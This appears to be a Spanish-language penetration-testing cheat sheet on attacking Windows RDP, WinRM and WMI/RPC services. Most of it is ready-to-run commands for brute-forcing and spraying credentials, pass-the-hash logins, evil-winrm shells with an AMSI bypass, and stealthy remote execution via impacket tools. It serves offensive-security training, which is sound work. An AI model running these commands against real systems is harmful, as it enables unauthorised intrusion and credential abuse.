# Gestión remota en Windows — RDP (3389), WinRM (5985/5986), WMI/RPC (135)

> Protocolos para administrar Windows en remoto. Con credenciales válidas, cualquiera de ellos puede darte una shell; sin ellas, sirven para filtrar información (nombre de equipo, dominio, usuarios).

---

## 🧭 Ruta rápida

1. Estos servicios necesitan **credenciales**. Sin ellas, úsalos solo para sacar info (RDP `rdp-ntlm-info` → dominio/equipo).
2. Con credenciales, elige shell: **WinRM (5985)** → `evil-winrm`; **SMB admin (445)** → `psexec`/`wmiexec`; **solo RDP** → `xfreerdp`.
3. Prueba cada credencial/hash por **los tres** (reutilización, pass-the-hash).
- **Deja estos servicios y pasa al siguiente si:** no tienes credenciales (vuelve en cuanto las consigas; suelen ser la shell inicial).

---

## RDP (3389)

> Escritorio remoto. Qué buscamos: **info NTLM** (equipo/dominio), **acceso con credenciales**, y versiones vulnerables (BlueKeep).

```bash
nmap -p3389 -sV -sC $IP
nmap -p3389 --script "rdp-ntlm-info,rdp-enum-encryption" $IP
# BlueKeep (CVE-2019-0708) — Win7/2008. Comprueba; explotación inestable.
nmap -p3389 --script rdp-vuln-ms12-020 $IP
```
`rdp-ntlm-info` filtra nombre de equipo, **dominio**, versión del SO → útil aunque no tengas credenciales.

### Acceso
```bash
xfreerdp /u:<user> /p:'<pass>' /v:$IP /cert:ignore +clipboard /dynamic-resolution
xfreerdp /u:<user> /d:$DOMAIN /p:'<pass>' /v:$IP /cert:ignore
# Pass-the-Hash por RDP (si Restricted Admin está activo)
xfreerdp /u:<user> /pth:<nthash> /v:$IP /cert:ignore
# validar credenciales en masa
nxc rdp $IP -u users.txt -p pass.txt
```

**Opciones:**

| Opción | Origen | Qué hace |
|--------|--------|----------|
| `xfreerdp /u /p /v` | *user / pass / v=destino* | usuario / contraseña / servidor |
| `/cert:ignore` | — | ignora el certificado del servidor |
| `/pth:` | *pass the hash* | autentica con el hash NT |
| `evil-winrm -i -u -p` | *ip / user / pass* | shell por WinRM |
| `evil-winrm -H` | *hash* | pass-the-hash |
### Fuerza bruta (con cuidado por lockout)
```bash
hydra -L users.txt -P pass.txt rdp://$IP
```
- Montar un share para mover archivos dentro de la sesión RDP: `xfreerdp ... /drive:loot,/ruta/local`.

---

## WinRM (5985 HTTP / 5986 HTTPS)

> Administración remota de Windows (PowerShell remoting). Con credenciales de un usuario del grupo **Remote Management Users** o admin, da una shell cómoda.

```bash
nmap -p5985,5986 -sV $IP
# validar credenciales (aparece "Pwn3d!" si puedes ejecutar)
nxc winrm $IP -u <user> -p <pass>
nxc winrm $IP -u users.txt -p pass.txt
```
### Shell con evil-winrm
```bash
evil-winrm -i $IP -u <user> -p '<pass>'
evil-winrm -i $IP -u <user> -H <nthash>            # pass-the-hash
evil-winrm -i $IP -u <user> -p '<pass>' -s /ruta/scripts -e /ruta/exes   # cargar scripts/exes
# dentro: upload <f>, download <f>, menu (carga funciones), Bypass-4MSI
```
WinRM es, en muchas máquinas Windows/AD, el camino más limpio para la shell inicial una vez tienes credenciales.

---

## WMI / RPC / DCOM (135 + puertos dinámicos)

> El endpoint mapper (135) y RPC permiten enumerar y, con credenciales admin, ejecutar comandos.

```bash
nmap -p135 -sV $IP
# enumerar endpoints RPC
impacket-rpcdump $IP
rpcdump.py $IP
# ejecución de comandos (con credenciales admin locales)
impacket-wmiexec  $DOMAIN/<user>:<pass>@$IP        # shell semi-interactiva vía WMI
impacket-dcomexec $DOMAIN/<user>:<pass>@$IP
impacket-atexec   $DOMAIN/<user>:<pass>@$IP "whoami"   # vía tareas programadas
nxc wmi $IP -u <user> -p <pass>
```
`wmiexec` es más sigiloso que `psexec` (no crea servicio). Todos aceptan `-hashes :<nthash>` para pass-the-hash.

---

## Resumen: con credenciales, ¿qué uso para la shell?

| Situación | Herramienta |
|-----------|-------------|
| Usuario en "Remote Management Users" / admin, 5985 abierto | `evil-winrm` |
| Admin local, 445 abierto | `impacket-psexec` / `wmiexec` / `nxc smb -x` |
| Solo 3389 y quiero GUI | `xfreerdp` |
| Quiero sigilo | `wmiexec` / `dcomexec` / `atexec` |

## Qué llevarte

- [ ] RDP: info NTLM (equipo/dominio), ¿acceso?, ¿BlueKeep?
- [ ] WinRM: ¿credenciales válidas ("Pwn3d!")? → `evil-winrm`.
- [ ] WMI/RPC: endpoints, ¿ejecución con credenciales admin?
- [ ] Toda credencial/hash probada por los tres protocolos.
